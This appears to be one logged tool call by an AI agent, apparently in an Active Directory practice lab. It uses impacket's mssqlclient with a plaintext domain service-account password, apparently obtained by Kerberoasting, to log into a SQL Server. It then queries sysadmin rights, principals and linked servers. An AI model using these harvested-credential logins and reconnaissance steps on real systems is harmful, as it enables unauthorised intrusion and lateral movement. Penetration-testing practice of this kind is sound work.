# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","command":"cd /tmp \u0026\u0026 printf '%s\\n' \"SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin') AS issa\" \"GO\" \"SELECT name, type_desc FROM sys.server_principals WHERE type IN ('S','U','G')\" \"GO\" \"EXEC sp_linkedservers\" \"GO\" \"SELECT name, data_source, is_linked FROM sys.servers\" \"GO\" \"SELECT r.name AS role_name FROM sys.server_role_members m JOIN sys.server_principals r ON m.role_principal_id=r.principal_id JOIN sys.server_principals p ON m.member_principal_id=p.principal_id WHERE p.name='NORTH\\\\sql_svc'\" \"GO\" \"exit\" \u003e /tmp/sq2.txt; timeout 60 mssqlclient.py 'NORTH/sql_svc:YouWillNotKerboroast1ngMeeeeee@192.168.56.22' -windows-auth -port 1433 \u003c /tmp/sq2.txt 2\u003e\u00261 | grep -v Cryptography | head -70","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"cd /tmp \u0026\u0026 printf '%s\\n' \"SELECT SYSTEM_USER, IS_SRVROLEMEMBER('sysadmin') AS issa\" \"GO\" \"SELECT name, type_desc FROM sys.server_principals WHERE type IN ('S','U','G')\" \"GO\" \"EXEC sp_linkedservers\" \"GO\" \"SELECT name, data_source, is_linked FROM sys.servers\" \"GO\" \"SELECT r.name AS role_name FROM sys.server_role_members m JOIN sys.server_principals r ON m.role_principal_id=r.principal_id JOIN sys.server_principals p ON m.member_principal_id=p.principal_id WHERE p.name='NORTH\\\\sql_svc'\" \"GO\" \"exit\" \u003e /tmp/sq2.txt; timeout 60 mssqlclient.py 'NORTH/sql_svc:YouWillNotKerboroast1ngMeeeeee@192.168.56.22' -windows-auth -port 1433 \u003c /tmp/sq2.txt 2\u003e\u00261 | grep -v Cryptography | head -70","timeout":120},"identifier":"mssqlclient_windows_auth_queries"}
```

